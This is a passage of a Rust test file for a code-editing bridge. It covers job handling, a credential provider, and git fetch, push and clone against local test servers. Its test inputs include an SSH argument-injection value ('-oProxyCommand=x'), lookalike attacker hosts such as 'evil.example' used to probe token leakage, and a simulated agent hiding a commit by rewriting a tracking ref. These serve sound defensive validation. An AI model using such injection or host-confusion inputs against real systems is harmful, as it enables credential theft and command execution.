        assert_eq!(cancel(id).status, OK);
    }
    // An ended job is kept until its end has been read; then it makes room.
    for &id in &ids[..MAX_JOBS - 1] {
        let last = drain(id).pop().unwrap();
        assert_eq!(last["result"]["failure"], "cancelled");
    }
    let next = start_job(0, |_: &JobContext| Ok(json!({"ok": true}))).expect("room after an end");
    assert_eq!(
        wait(ids[0], 0, 0).status,
        HANDLE,
        "the oldest read job made room"
    );
    assert_eq!(drain(next).pop().unwrap()["result"], json!({"ok": true}));
    drain(ids[MAX_JOBS - 1]);
}

#[test]
fn job_wait_timeout_returns_running() {
    let _serial = serial();
    let id = start_job(0, until_cancelled).unwrap();
    let began = Instant::now();
    let out = wait(id, 0, 200);
    let took = began.elapsed();
    assert_eq!(out.status, OK);
    let update = out.json();
    assert_eq!(update["state"], "running");
    assert_eq!(update["seq"], 0);
    assert_eq!(update["out"], "");
    assert_eq!(update["dropped"], 0);
    assert_eq!(update["status"], Value::Null);
    assert_eq!(update["result"], Value::Null);
    assert!(took >= Duration::from_millis(150), "{took:?}");
    assert!(took < Duration::from_secs(2), "{took:?}");
    // timeoutMs 0 answers at once.
    let began = Instant::now();
    assert_eq!(wait(id, 0, 0).json()["state"], "running");
    assert!(began.elapsed() < Duration::from_millis(150));
    for input in [
        json!({"job": id, "afterSeq": 0, "timeoutMs": 1001}),
        json!({"job": id, "afterSeq": 1, "timeoutMs": 0}),
        json!({"job": id, "extra": 0}),
        json!({}),
    ] {
        let out = send(JOB_WAIT, 0, 0, input.clone());
        assert_eq!(out.status, INVALID, "{input}");
        assert_eq!(out.json()["code"], "badRequest", "{input}");
    }
    let out = wait(u64::MAX, 0, 0);
    assert_eq!(out.status, HANDLE);
    assert_eq!(out.json()["code"], "noJob");
    assert_eq!(cancel(id).status, OK);
    drain(id);
}

#[test]
fn job_cancel_twice_ok() {
    let _serial = serial();
    let id = start_job(0, until_cancelled).unwrap();
    for _ in 0..2 {
        let out = cancel(id);
        assert_eq!(out.status, OK);
        assert!(out.bytes.is_empty());
    }
    let last = drain(id).pop().unwrap();
    assert_eq!(last["state"], "done");
    assert_eq!(last["status"], INVALID);
    assert_eq!(last["result"]["failure"], "cancelled");
    // Once its end was read the job is gone: the same answer as an unknown job.
    let out = cancel(id);
    assert_eq!(out.status, HANDLE);
    assert_eq!(out.json()["code"], "noJob");
    let out = cancel(u64::MAX);
    assert_eq!(out.status, HANDLE);
    assert_eq!(out.json()["code"], "noJob");
    assert_eq!(send(JOB_CANCEL, 0, 0, json!({"job": "1"})).status, INVALID);
}

#[test]
fn job_output_is_capped() {
    use base64::Engine as _;
    let _serial = serial();
    const TOTAL: usize = 5 << 20;
    let (written, written_rx) = std::sync::mpsc::channel();
    let id = start_job(0, move |job: &JobContext| {
        let chunk: Vec<u8> = (0..64 << 10).map(|i| (i % 251) as u8).collect();
        for _ in 0..TOTAL / chunk.len() {
            job.output(&chunk);
        }
        job.progress(Progress {
            phase: "receiving".into(),
            done: 5,
            total: 5,
        });
        written.send(()).unwrap();
        Ok(json!({"bytes": TOTAL}))
    })
    .unwrap();
    written_rx.recv_timeout(Duration::from_secs(30)).unwrap();
    let updates = drain(id);
    let mut out = Vec::new();
    let mut dropped = 0;
    for update in &updates {
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(update["out"].as_str().unwrap())
            .unwrap();
        assert!(bytes.len() <= MAX_JOB_WAIT_BYTES);
        out.extend_from_slice(&bytes);
        dropped += update["dropped"].as_u64().unwrap();
    }
    assert!(dropped > 0);
    assert_eq!(updates[0]["dropped"], (TOTAL - MAX_JOB_OUTPUT_BYTES) as u64);
    assert!(updates[1..].iter().all(|u| u["dropped"] == 0));
    assert_eq!(out.len(), MAX_JOB_OUTPUT_BYTES);
    assert_eq!(dropped as usize + out.len(), TOTAL);
    // What is kept is the newest output, in order.
    let expected: Vec<u8> = (0..TOTAL)
        .map(|i| ((i % (64 << 10)) % 251) as u8)
        .skip(TOTAL - MAX_JOB_OUTPUT_BYTES)
        .collect();
    assert!(out == expected);
    let last = updates.last().unwrap();
    assert_eq!(last["seq"], TOTAL as u64);
    assert_eq!(last["status"], OK);
    assert_eq!(last["result"], json!({"bytes": TOTAL}));
    assert_eq!(
        last["progress"],
        json!({"phase": "receiving", "done": 5, "total": 5})
    );
    // Only the end's update says done; the ones before it are running.
    assert!(
        updates[..updates.len() - 1]
            .iter()
            .all(|u| u["state"] == "running")
    );
}

#[test]
fn job_failures_and_panics_end_in_the_result() {
    let _serial = serial();
    let failed = start_job(0, |_: &JobContext| {
        Err(Error::with_paths(
            Code::Conflict,
            "in the way",
            vec!["a.txt".into()],
        ))
    })
    .unwrap();
    let last = drain(failed).pop().unwrap();
    assert_eq!(last["status"], INVALID);
    assert_eq!(
        last["result"],
        json!({"failure": "conflict", "message": "invalid: in the way", "detail": {"paths": ["a.txt"]}})
    );
    let panicked = start_job(0, |_: &JobContext| -> Result<Value, Error> {
        panic!("job probe")
    })
    .unwrap();
    let last = drain(panicked).pop().unwrap();
    assert_eq!(last["status"], PANIC);
    assert_eq!(last["result"]["failure"], "internal");
}

#[test]
fn progress_wakes_a_waiter() {
    let _serial = serial();
    let (go, go_rx) = std::sync::mpsc::channel::<()>();
    let id = start_job(0, move |job: &JobContext| {
        go_rx.recv().unwrap();
        job.progress(Progress {
            phase: "counting".into(),
            done: 1,
            total: 10,
        });
        until_cancelled(job)
    })
    .unwrap();
    let waiter = std::thread::spawn(move || wait(id, 0, 1000).json());
    std::thread::sleep(Duration::from_millis(50));
    let began = Instant::now();
    go.send(()).unwrap();
    let update = waiter.join().unwrap();
    assert!(began.elapsed() < Duration::from_millis(900));
    assert_eq!(update["state"], "running");
    assert_eq!(
        update["progress"],
        json!({"phase": "counting", "done": 1, "total": 10})
    );
    assert_eq!(cancel(id).status, OK);
    drain(id);
}

#[test]
fn closing_a_project_cancels_its_jobs() {
    let _serial = serial();
    let project = Project::new(&[("a.txt", "a\n")]);
    let id = start_job(project.id, until_cancelled).unwrap();
    let other = start_job(0, until_cancelled).unwrap();
    assert_eq!(start_job(u64::MAX, until_cancelled), Err(HANDLE));
    drop(project);
    // The closed project's job is cancelled; once it ends it may be forgotten unread (see
    // `closing_a_project_forgets_its_jobs`), so its end is either read as `cancelled` or the
    // job is gone. Never left running.
    let began = Instant::now();
    loop {
        let out = wait(id, 0, 0);
        if out.status == HANDLE {
            assert_eq!(out.json()["code"], "noJob");
            break;
        }
        let update = out.json();
        if update["state"] == "done" {
            assert_eq!(update["result"]["failure"], "cancelled");
            break;
        }
        assert!(began.elapsed() < Duration::from_secs(10), "never cancelled");
        std::thread::sleep(Duration::from_millis(2));
    }
    assert_eq!(wait(other, 0, 0).json()["state"], "running");
    assert_eq!(cancel(other).status, OK);
    drain(other);
}

// The test provider: what it was asked, and what it answers.
static ASKED: Mutex<Vec<(u32, Vec<u8>, usize)>> = Mutex::new(Vec::new());
static ANSWER: Mutex<(i32, Vec<u8>, usize)> = Mutex::new((0, Vec::new(), 0));
const SENTINEL: &[u8] = b"SENKO-SENTINEL-7f3a";

unsafe extern "C" fn test_provider(
    kind: u32,
    request: *const u8,
    request_len: usize,
    out: *mut u8,
    out_cap: usize,
    out_len: *mut usize,
) -> i32 {
    // SAFETY: the bridge passes a readable request and a writable out of out_cap bytes.
    let request = unsafe { std::slice::from_raw_parts(request, request_len) }.to_vec();
    ASKED.lock().unwrap().push((kind, request, out_cap));
    let (status, bytes, claimed) = ANSWER.lock().unwrap().clone();
    let n = bytes.len().min(out_cap);
    // SAFETY: n <= out_cap.
    unsafe {
        std::ptr::copy_nonoverlapping(bytes.as_ptr(), out, n);
        *out_len = if claimed > 0 { claimed } else { bytes.len() };
    }
    status
}

fn answer(status: i32, bytes: &[u8], claimed: usize) {
    *ANSWER.lock().unwrap() = (status, bytes.to_vec(), claimed);
    ASKED.lock().unwrap().clear();
}

fn asked() -> Vec<(u32, Value, usize)> {
    ASKED
        .lock()
        .unwrap()
        .iter()
        .map(|(kind, request, cap)| (*kind, serde_json::from_slice(request).unwrap(), *cap))
        .collect()
}

#[test]
fn credential_provider_out_is_zeroed() {
    let _serial = serial();
    se_set_credential_provider(Some(test_provider));
    answer(0, SENTINEL, 0);
    let request = br#"{"kind":"githubToken"}"#;
    let mut out = vec![0xA5u8; CREDENTIAL_OUT_BYTES];
    let secret =
        senko_code_bridge::credentials::__ask_into(SE_CRED_GITHUB_TOKEN, request, &mut out)
            .expect("the provider answered");
    assert_eq!(&secret[..], SENTINEL);
    assert!(out.iter().all(|&b| b == 0), "out is zeroed after the copy");
    // A refusal, and a length past the buffer, zero it too and give nothing.
    for (status, claimed) in [(1, 0), (0, CREDENTIAL_OUT_BYTES + 1), (2, 0)] {
        answer(status, SENTINEL, claimed);
        let mut out = vec![0xA5u8; CREDENTIAL_OUT_BYTES];
        let got =
            senko_code_bridge::credentials::__ask_into(SE_CRED_GITHUB_TOKEN, request, &mut out);
        assert!(got.is_none(), "status {status}, length {claimed}");
        assert!(out.iter().all(|&b| b == 0));
    }
    se_set_credential_provider(None);
}

#[test]
fn credential_requests_carry_the_url_and_never_userinfo() {
    let _serial = serial();
    let creds = HostCredentials::new(7);
    se_set_credential_provider(None);
    assert!(
        creds
            .github_token("https://github.com/o/r.git", "github.com", Purpose::Push)
            .is_none()
    );

    se_set_credential_provider(Some(test_provider));
    answer(0, SENTINEL, 0);
    let token = creds
        .github_token("https://github.com/o/r.git", "github.com", Purpose::Push)
        .expect("a token");
    assert_eq!(token.as_bytes(), SENTINEL);
    assert_eq!(
        asked(),
        [(
            SE_CRED_GITHUB_TOKEN,
            json!({"kind": "githubToken", "url": "https://github.com/o/r.git", "host": "github.com", "purpose": "push", "project": 7}),
            CREDENTIAL_OUT_BYTES
        )]
    );
    for purpose in [Purpose::Clone, Purpose::Fetch, Purpose::Pull] {
        answer(0, SENTINEL, 0);
        assert!(
            creds
                .github_token("https://github.com/o/r", "github.com", purpose)
                .is_some()
        );
    }

    // Never asked: userinfo, another host than the URL's, not https, a query, a fragment,
    // control characters, an empty host, or an SSH purpose.
    for (url, host, purpose) in [
        (
            "https://x-access-token:t@github.com/o/r.git",
            "github.com",
            Purpose::Push,
        ),
        (
            "https://user@github.com/o/r.git",
            "github.com",
            Purpose::Fetch,
        ),
        (
            "https://github.com.evil.example/o/r.git",
            "github.com",
            Purpose::Fetch,
        ),
        (
            "https://evil.example/github.com/o/r.git",
            "github.com",
            Purpose::Fetch,
        ),
        ("http://github.com/o/r.git", "github.com", Purpose::Fetch),
        ("ssh://git@github.com/o/r.git", "github.com", Purpose::Fetch),
        (
            "https://github.com/o/r.git?x=1",
            "github.com",
            Purpose::Fetch,
        ),
        ("https://github.com/o/r.git#f", "github.com", Purpose::Fetch),
        ("https://github.com/o/r\n.git", "github.com", Purpose::Fetch),
        ("https:///o/r.git", "", Purpose::Fetch),
        ("https://github.com/o/r.git", "github.com", Purpose::Ssh),
    ] {
        answer(0, SENTINEL, 0);
        assert!(creds.github_token(url, host, purpose).is_none(), "{url}");
        assert!(asked().is_empty(), "{url} reached the provider");
    }
    // The host is compared without case or port, and sent lowercase.
    answer(0, SENTINEL, 0);
    assert!(
        creds
            .github_token(
                "https://GitHub.com:443/o/r.git",
                "github.com",
                Purpose::Fetch
            )
            .is_some()
    );
    assert_eq!(asked()[0].1["host"], "github.com");
    // A loopback test server may be plain http.
    answer(0, SENTINEL, 0);
    assert!(
        creds
            .github_token("http://127.0.0.1:8080/o/r.git", "127.0.0.1", Purpose::Clone)
            .is_some()
    );

    // Answers that are not a token are none: empty, not UTF-8, spaces or control characters.
    for bad in [&b""[..], &b"\xff\xfe"[..], b"tok en", b"tok\nen"] {
        answer(0, bad, 0);
        assert!(
            creds
                .github_token("https://github.com/o/r", "github.com", Purpose::Push)
                .is_none()
        );
    }

    // The SSH seed: exactly 32 bytes.
    let seed = [7u8; 32];
    answer(0, &seed, 0);
    assert_eq!(*creds.ssh_seed().expect("a seed"), seed);
    assert_eq!(
        asked(),
        [(
            SE_CRED_SSH_SEED,
            json!({"kind": "sshSeed", "purpose": "ssh", "project": 7}),
            CREDENTIAL_OUT_BYTES
        )]
    );
    for bad in [&seed[..31], &[7u8; 33][..]] {
        answer(0, bad, 0);
        assert!(creds.ssh_seed().is_none());
    }
    answer(1, &seed, 0);
    assert!(creds.ssh_seed().is_none());
    se_set_credential_provider(None);
}

/// Waits (up to 10 s) until `cond` holds of the registry's job counts.
fn until_counts(what: &str, cond: impl Fn((usize, usize, usize, usize, usize)) -> bool) {
    let began = Instant::now();
    while !cond(senko_code_bridge::jobs::__job_counts()) {
        assert!(began.elapsed() < Duration::from_secs(10), "never: {what}");
        std::thread::sleep(Duration::from_millis(2));
    }
}

fn assert_gone(id: u64) {
    for out in [wait(id, 0, 0), cancel(id)] {
        assert_eq!(out.status, HANDLE, "job {id}");
        assert_eq!(out.json()["code"], "noJob", "job {id}");
    }
}

#[test]
fn a_read_end_forgets_the_job() {
    let _serial = serial();
    let before = senko_code_bridge::jobs::__job_counts();
    let id = start_job(0, |_: &JobContext| Ok(json!(1))).unwrap();
    assert_eq!(drain(id).pop().unwrap()["result"], 1);
    assert_gone(id);
    assert_eq!(senko_code_bridge::jobs::__job_counts(), before);
}

#[test]
fn ended_jobs_nobody_reads_never_block_a_start() {
    let _serial = serial();
    let before = senko_code_bridge::jobs::__job_counts();
    assert_eq!(before.0, 0, "no job left by another test");
    let mut ids = Vec::new();
    for i in 0..MAX_JOBS {
        ids.push(start_job(0, move |_: &JobContext| Ok(json!(i))).unwrap());
    }
    until_counts("16 ended", |c| c.1 == MAX_JOBS);
    // Nobody read any of them; a 17th start forgets the oldest ended one.
    let next = start_job(0, until_cancelled).expect("ended jobs make room");
    assert_gone(ids[0]);
    assert_eq!(
        wait(ids[1], 0, 0).json()["result"],
        1,
        "the others are kept"
    );
    for &id in &ids[2..] {
        drain(id);
    }
    assert_eq!(cancel(next).status, OK);
    drain(next);
    assert_eq!(senko_code_bridge::jobs::__job_counts(), before);
}

#[test]
fn a_running_job_is_never_forgotten() {
    let _serial = serial();
    let before = senko_code_bridge::jobs::__job_counts();
    let mut running = Vec::new();
    for _ in 0..MAX_JOBS - 1 {
        running.push(start_job(0, until_cancelled).unwrap());
    }
    let ended = start_job(0, |_: &JobContext| Ok(json!("ended"))).unwrap();
    until_counts("one ended", |c| c.1 == 1);
    let extra = start_job(0, until_cancelled).expect("the ended job makes room");
    assert_gone(ended);
    assert_eq!(
        start_job(0, until_cancelled),
        Err(LIMIT),
        "only running jobs left"
    );
    running.push(extra);
    for &id in &running {
        assert_eq!(wait(id, 0, 0).json()["state"], "running");
        assert_eq!(cancel(id).status, OK);
    }
    for &id in &running {
        drain(id);
    }
    assert_eq!(senko_code_bridge::jobs::__job_counts(), before);
}

#[test]
fn closing_a_project_forgets_its_jobs() {
    let _serial = serial();
    let before = senko_code_bridge::jobs::__job_counts();
    let project = Project::new(&[("a.txt", "a\n")]);
    let running = start_job(project.id, until_cancelled).unwrap();
    let ended = start_job(project.id, |_: &JobContext| Ok(json!(0))).unwrap();
    let other = start_job(0, until_cancelled).unwrap();
    until_counts("one ended", |c| c.1 == 1);
    drop(project);
    // Ended ones go at once; running ones are cancelled and go when they end, unread.
    assert_gone(ended);
    until_counts("the running one forgotten", |c| c.0 == before.0 + 1);
    assert_gone(running);
    assert_eq!(wait(other, 0, 0).json()["state"], "running");
    assert_eq!(cancel(other).status, OK);
    drain(other);
    assert_eq!(senko_code_bridge::jobs::__job_counts(), before);
}

// Network git (SE_GIT_FETCH, SE_GIT_PUSH, SE_CLONE_START with "auth"): local servers only.
// The bridge's tests build the engine with `test-remote`, under which http://127.0.0.1:<port>
// stands for GitHub.
const GIT_FETCH: u32 = 106;
const GIT_PUSH: u32 = 108;

#[path = "../../engine/tests/support/git_server.rs"]
mod git_server;

/// `SE_CONFIGURE` with a state folder in `dir` and, if given, `remotes` as the test root.
fn configure(dir: &Path, remotes: Option<&Path>) {
    let state = dir.join("state");
    fs::create_dir_all(&state).unwrap();
    let mut input = json!({"stateDir": state});
    if let Some(remotes) = remotes {
        input["testRemoteRoot"] = json!(remotes);
    }
    assert_eq!(send(CONFIGURE, 0, 0, input).status, OK);
}

fn job_of(out: &Out) -> u64 {
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    out.json()["job"].as_u64().expect("{\"job\":n}")
}

/// Every update of a job until its end, and every byte the host was handed for it (the JSON
/// of each update and its decoded output).
fn drain_bytes(job: u64) -> (Value, Vec<u8>) {
    use base64::Engine as _;
    let updates = drain(job);
    let mut bytes = Vec::new();
    for update in &updates {
        bytes.extend(serde_json::to_vec(update).unwrap());
        let out = base64::engine::general_purpose::STANDARD
            .decode(update["out"].as_str().unwrap())
            .unwrap();
        bytes.extend(out);
    }
    (updates.last().unwrap().clone(), bytes)
}

fn fetch_input(url: &str) -> Value {
    json!({"url": url, "remoteName": "origin"})
}

fn push_input(url: &str, branch: &str, set_upstream: bool, expect: &str) -> Value {
    json!({"url": url, "remoteName": "origin", "branch": branch, "setUpstream": set_upstream, "expect": expect})
}

fn head_of(root: &Path) -> String {
    git2::Repository::open(root)
        .unwrap()
        .head()
        .unwrap()
        .target()
        .unwrap()
        .to_string()
}

const GIT_OUTGOING: u32 = 119;
const GIT_DISCARD_MERGE: u32 = 120;

/// Task 10a fix round 1: SE_GIT_OUTGOING is a job whose result is the remote's own answer for
/// the branch and the commits a push would send (a rewritten tracking ref changes nothing);
/// SE_GIT_DISCARD_MERGE clears a MERGE_HEAD the engine did not record and answers the status.
#[test]
fn outgoing_and_discard_outside_merge_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let url = git_server::file_url(&remotes.join("r.git"));
    let project = git_project();
    let base = head_of(&project.root());
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", true, &base),
    )));
    assert_eq!(last["status"], OK, "{last}");
    let repo = git2::Repository::open(project.root()).unwrap();
    let sig = git2::Signature::now("Test", "test@example.com").unwrap();
    let mut tip = repo.head().unwrap().peel_to_commit().unwrap();
    let mut made = Vec::new();
    for message in ["A", "B"] {
        let oid = repo
            .commit(
                Some("HEAD"),
                &sig,
                &sig,
                message,
                &tip.tree().unwrap(),
                &[&tip],
            )
            .unwrap();
        made.push(oid);
        tip = repo.find_commit(oid).unwrap();
    }
    // The agent hides A by moving the tracking ref onto it.
    repo.reference("refs/remotes/origin/main", made[0], true, "agent")
        .unwrap();
    let input = json!({"url": url, "branch": "main", "expect": made[1].to_string()});
    let (last, _) = drain_bytes(job_of(&send(GIT_OUTGOING, project.id, 0, input)));
    assert_eq!(last["status"], OK, "{last}");
    let result = &last["result"];
    assert_eq!(result["state"], "ahead");
    assert_eq!(result["remoteOid"], base.as_str());
    assert_eq!(result["count"], 2);
    assert_eq!(result["countExact"], true);
    assert_eq!(
        result["commits"],
        json!([{"oid": made[1].to_string(), "summary": "B"}, {"oid": made[0].to_string(), "summary": "A"}])
    );
    // Bad input refuses before a job.
    let out = send(
        GIT_OUTGOING,
        project.id,
        0,
        json!({"url": url, "branch": "main"}),
    );
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("badRequest"))
    );

    // A MERGE_HEAD the engine did not record: flagged, the commit refuses, the discard clears it.
    std::fs::write(
        project.root().join(".git/MERGE_HEAD"),
        format!("{}\n", made[0]),
    )
    .unwrap();
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(status["outsideMerge"], true);
    assert_eq!(status["merging"], false);
    assert!(status.get("mergeParents").is_none());
    let author = json!({"name": "Ada", "email": "ada@example.com"});
    fs::write(project.root().join("a.txt"), "changed\n").unwrap();
    send(GIT_STAGE, project.id, 0, json!({"path": "a.txt"}));
    for input in [
        json!({"message": "m", "author": author}),
        json!({"message": "m", "author": author, "dryRun": true}),
    ] {
        let out = send(GIT_COMMIT, project.id, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("outsideMerge"))
        );
    }
    let out = send(GIT_DISCARD_MERGE, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["outsideMerge"], false);
    assert!(!project.root().join(".git/MERGE_HEAD").exists());
    let out = send(GIT_DISCARD_MERGE, project.id, 0, json!({}));
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("notMerging"))
    );
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "m", "author": author}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
}

#[test]
fn git_network_actions_need_a_project() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let url = git_server::file_url(&remotes.join("r.git"));
    for (action, input) in [
        (GIT_FETCH, fetch_input(&url)),
        (GIT_PUSH, push_input(&url, "main", false, &"0".repeat(40))),
    ] {
        assert_eq!(send(action, 0, 0, input.clone()).status, HANDLE);
        assert_eq!(send(action, u64::MAX, 0, input.clone()).status, HANDLE);
        // Not a repository: the job ends with notRepo.
        let project = Project::new(&[("a.txt", "one\n")]);
        let (last, _) = drain_bytes(job_of(&send(action, project.id, 0, input)));
        assert_eq!(last["status"], INVALID);
        assert_eq!(last["result"]["failure"], "notRepo");
    }
}

#[test]
fn fetch_and_push_run_as_jobs() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    let bare = git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let url = git_server::file_url(&remotes.join("r.git"));
    let project = git_project();
    let head = head_of(&project.root());

    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", true, &head),
    )));
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(
        last["result"],
        json!({"branch": "main", "oid": head, "tracking": "origin/main", "upstream": "origin/main"})
    );
    assert_eq!(
        bare.find_reference("refs/heads/main")
            .unwrap()
            .target()
            .unwrap()
            .to_string(),
        head
    );

    let theirs = git_server::commits(&bare, "main", 1, 0);
    let (last, _) = drain_bytes(job_of(&send(GIT_FETCH, project.id, 0, fetch_input(&url))));
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(last["result"], json!({"updated": 1, "shallow": false}));
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(
        (status["upstream"].as_str(), status["behind"].as_u64()),
        (Some("origin/main"), Some(1))
    );

    // A local commit on top of the old head: not a fast-forward, never forced.
    let repo = git2::Repository::open(project.root()).unwrap();
    let parent = repo.head().unwrap().peel_to_commit().unwrap();
    let sig = git2::Signature::now("Test", "test@example.com").unwrap();
    repo.commit(
        Some("HEAD"),
        &sig,
        &sig,
        "mine",
        &parent.tree().unwrap(),
        &[&parent],
    )
    .unwrap();
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", false, &head_of(&project.root())),
    )));
    assert_eq!(last["status"], INVALID);
    assert_eq!(last["result"]["failure"], "rejected", "{last}");
    // The commit the host showed is no longer the branch's: stale, nothing sent.
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", false, &head),
    )));
    assert_eq!(last["result"]["failure"], "stale", "{last}");
    assert_eq!(
        bare.find_reference("refs/heads/main").unwrap().target(),
        Some(theirs)
    );
    // Without "expect" nothing starts.
    let out = send(
        GIT_PUSH,
        project.id,
        0,
        json!({"url": url, "remoteName": "origin", "branch": "main"}),
    );
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("badRequest"))
    );
    assert_eq!(
        bare.find_reference("refs/heads/main").unwrap().target(),
        Some(theirs)
    );

    // Names are checked in the job.
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "-f", false, &"0".repeat(40)),
    )));
    assert_eq!(last["result"]["failure"], "badRequest");
}

#[test]
fn remote_urls_are_checked_before_a_job_starts() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    git_server::bare(&remotes.join("r.git"));
    let outside = TempDir::new().unwrap();
    git_server::bare(&outside.path().join("o.git"));
    let outside_url = git_server::file_url(&outside.path().canonicalize().unwrap().join("o.git"));
    let inside_url = git_server::file_url(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let project = git_project();
    let jobs = senko_code_bridge::jobs::__job_counts().0;
    for url in [
        "https://x-access-token:secret-pw@github.com/o/r.git",
        "https://user@github.com/o/r.git",
        // SSH without a user name, or with a path that could be an option.
        "ssh://github.com/o/r.git",
        "github.com:o/r.git",
        "git@github.com:-oProxyCommand=x",
        "http://example.com/o/r.git",
        "https://github.com/o/r.git?secret-q=1",
        outside_url.as_str(),
    ] {
        for (action, input) in [
            (GIT_FETCH, fetch_input(url)),
            (GIT_PUSH, push_input(url, "main", false, &"0".repeat(40))),
        ] {
            let out = send(action, project.id, 0, input);
            assert_eq!(out.status, INVALID, "{url}");
            assert_eq!(out.json()["code"], "badRemote", "{url}");
            let text = String::from_utf8_lossy(&out.bytes);
            assert!(!text.contains("secret") && !text.contains(url), "{text}");
        }
    }
    // Unknown fields: badRequest, and the URL is never repeated.
    let secret = "https://github.com/o/secret.git";
    let out = send(
        GIT_PUSH,
        project.id,
        0,
        json!({"url": secret, "remoteName": "origin", "branch": "main", "expect": "0".repeat(40), "force": true}),
    );
    assert_eq!(out.json()["code"], "badRequest");
    assert!(!String::from_utf8_lossy(&out.bytes).contains("secret"));
    // Without a test root no file:// remote is used.
    configure(dir.path(), None);
    let out = send(GIT_FETCH, project.id, 0, fetch_input(&inside_url));
    assert_eq!(out.json()["code"], "badRemote");
    assert_eq!(
        senko_code_bridge::jobs::__job_counts().0,
        jobs,
        "no job started"
    );
    // Over 16 KiB: refused unread.
    let big = vec![b' '; (16 << 10) + 1];
    assert_eq!(call(GIT_FETCH, project.id, 0, &big).status, INVALID);
}

fn clone_to_end(clone: u64) -> (Value, Vec<u8>) {
    let began = Instant::now();
    let mut bytes = Vec::new();
    loop {
        let out = send(CLONE_POLL, 0, 0, json!({"clone": clone}));
        assert_eq!(out.status, OK);
        bytes.extend(&out.bytes);
        let state = out.json();
        if state["phase"] == "done" || state["phase"] == "failed" {
            return (state, bytes);
        }
        assert!(
            began.elapsed() < Duration::from_secs(60),
            "the clone never ended"
        );
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn clone_with_github_auth_asks_the_provider() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    let bare = git_server::bare(&remotes.join("r.git"));
    git_server::commits(&bare, "main", 3, 0);
    let token = std::str::from_utf8(SENTINEL).unwrap();
    let server = git_server::HttpServer::start(
        &remotes,
        git_server::Options {
            token: Some(token.into()),
            ..Default::default()
        },
    );
    let url = server.github_url("r.git");
    let parent = dir.path().join("parent");
    fs::create_dir(&parent).unwrap();
    se_set_credential_provider(Some(test_provider));
    answer(0, SENTINEL, 0);

    // Anonymous: never asks.
    let out = send(
        CLONE_START,
        0,
        0,
        json!({"url": url, "parent": parent, "name": "a"}),
    );
    let (state, _) = clone_to_end(out.json()["clone"].as_u64().unwrap());
    assert_eq!(state["failure"], "authRequired");
    assert!(asked().is_empty());

    let out = send(
        CLONE_START,
        0,
        0,
        json!({"url": url, "parent": parent, "name": "p", "auth": "github"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let (state, _) = clone_to_end(out.json()["clone"].as_u64().unwrap());
    assert_eq!(state["phase"], "done", "{state}");
    assert_eq!(
        asked(),
        [(
            SE_CRED_GITHUB_TOKEN,
            json!({"kind": "githubToken", "url": url, "host": "127.0.0.1", "purpose": "clone", "project": 0}),
            CREDENTIAL_OUT_BYTES
        )]
    );
    assert!(server.seen().users.iter().all(|u| u == "x-access-token"));
    let out = send(
        CLONE_START,
        0,
        0,
        json!({"url": url, "parent": parent, "name": "q", "auth": "gitlab"}),
    );
    assert_eq!(out.json()["code"], "badRequest");
    se_set_credential_provider(None);
}

#[test]
fn credentials_never_echo_through_the_bridge() {
    use base64::Engine as _;
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    let bare = git_server::bare(&remotes.join("r.git"));
    git_server::commits(&bare, "main", 1, 0);
    // Wants another token and answers every refusal with the request's URL and headers.
    let server = git_server::HttpServer::start(
        &remotes,
        git_server::Options {
            token: Some("the-right-one".into()),
            echo: true,
            ..Default::default()
        },
    );
    let url = server.github_url("r.git");
    configure(dir.path(), Some(&remotes));
    let project = git_project();
    let parent = dir.path().join("parent");
    fs::create_dir(&parent).unwrap();
    se_set_credential_provider(Some(test_provider));
    answer(0, SENTINEL, 0);

    let mut said = Vec::new();
    for (action, input) in [
        (GIT_FETCH, fetch_input(&url)),
        (
            GIT_PUSH,
            push_input(&url, "main", true, &head_of(&project.root())),
        ),
    ] {
        let out = send(action, project.id, 0, input);
        said.extend(&out.bytes);
        let (last, bytes) = drain_bytes(job_of(&out));
        assert_eq!(last["result"]["failure"], "auth", "{last}");
        said.extend(bytes);
    }
    let out = send(
        CLONE_START,
        0,
        0,
        json!({"url": url, "parent": parent, "name": "p", "auth": "github"}),
    );
    said.extend(&out.bytes);
    let (state, bytes) = clone_to_end(out.json()["clone"].as_u64().unwrap());
    assert_eq!(state["failure"], "authRequired");
